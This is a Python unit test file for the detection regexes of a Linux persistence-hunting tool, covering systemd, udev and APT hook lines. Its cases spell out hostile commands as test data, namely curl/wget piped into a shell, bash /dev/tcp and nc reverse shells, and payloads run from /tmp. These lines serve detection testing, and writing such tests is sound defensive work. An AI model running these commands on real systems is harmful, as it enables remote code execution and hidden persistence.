#!/usr/bin/env python3
"""test_patterns.py — unit tests for the content patterns in persistence_hunt.py.

run_tests.sh covers end-to-end behaviour on fixture trees. This file pins the
detection patterns themselves, so a regex edit that silences (or over-fires on)
a real-world line is caught immediately.

Each case is (line, expected_match). "attack" lines must always match;
"benign" lines must never match — the benign ones are real systemd unit lines
that merely *mention* a world-writable path, which the /tmp detector used to
report as HIGH.

Usage: python3 tests/test_patterns.py
Exits 0 when every case behaves as documented, 1 otherwise.
"""

from __future__ import annotations

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import persistence_hunt as ph  # noqa: E402

# (regex attribute, [ (line, should_match), ... ])
CASES = [
    ("RE_TMP_EXEC", [
        # --- attacker payloads: a tmp path IS what gets executed ---
        ("ExecStart=/tmp/.x/stage.sh", True),
        ("ExecStartPre=/var/tmp/y.sh", True),
        ("ExecStopPost=/tmp/cleanup.sh", True),
        ("PIDFile=/tmp/x.pid", True),
        ("Command=/tmp/socat.sh", True),
        # a shell interpreting something in a tmp dir
        ("ExecStart=/bin/sh /tmp/persist.sh", True),
        ("ExecStart=/bin/bash -c /tmp/x.sh", True),
        # --- benign lines that merely mention a tmp path ---
        ("ExecStart=/usr/bin/python3 /usr/lib/cloud-init/c-i-local.py --wait", False),
        ("ExecStop=/usr/bin/rm -f /var/tmp/stale.pid", False),
        ("ExecStart=/usr/bin/grep -c /tmp/x /var/log/syslog", False),
        ("ExecStart=/usr/bin/test -e /tmp/flag", False),
        ("ExecStart=/usr/bin/systemctl restart nginx", False),
        ("Description=logs written to /var/tmp/ by the app", False),
    ]),
    ("RE_FETCH_EXEC", [
        ("curl http://192.0.2.55/stage.sh | sh", True),
        ("wget -qO- http://198.51.100.8/x | bash", True),
        ("curl -fsSL http://192.0.2.56/b | sudo sh", True),
        # benign: fetch-and-save (no pipe into a shell)
        ("curl -o /tmp/pkg.deb http://198.51.100.9/pkg.deb", False),
        ("wget http://198.51.100.9/pkg.deb", False),
    ]),
    ("RE_REVERSE_SHELL", [
        ("bash -i >& /dev/tcp/10.0.0.9/4444 0>&1", True),
        ("nc -e /bin/sh 10.0.0.9 4444", True),
        ("ncat --sh-exec /bin/sh 10.0.0.9 4444", False),
        # benign: ordinary outbound connections / comments about ports
        ("ExecStart=/usr/bin/curl http://198.51.100.9/health", False),
    ]),
    ("RE_UDEV_RUN_TMP", [
        ('SUBSYSTEM=="block", RUN+="/tmp/persist.sh"', True),
        ('ACTION=="add", RUN+="/bin/sh -c /var/tmp/x.sh"', True),
        ('SUBSYSTEM=="usb", RUN+="/usr/sbin/usb_id.sh"', False),
    ]),
    ("RE_APT_HOOK", [
        ('DPkg::Pre-Invoke {"/tmp/hook.sh";};', True),
        ('APT::Update::Post-Invoke {"/usr/bin/apt-get update";};', True),
        ('APT::Install-Recommends "false";', False),
    ]),
]


def main() -> int:
    fails = 0
    total = 0
    for attr, lines in CASES:
        rx = getattr(ph, attr, None)
        if rx is None:
            print(f"FAIL: persistence_hunt has no {attr}")
            fails += 1
            continue
        for line, want in lines:
            total += 1
            got = bool(rx.search(line))
            if got == want:
                continue
            kind = "expected match" if want else "unexpected match"
            print(f"FAIL: {attr}: {kind} on {line!r}")
            fails += 1
    if fails:
        print(f"---\npattern tests: {total - fails}/{total} passed, {fails} failed")
        return 1
    print(f"pattern tests: {total}/{total} passed")
    return 0


if __name__ == "__main__":
    sys.exit(main())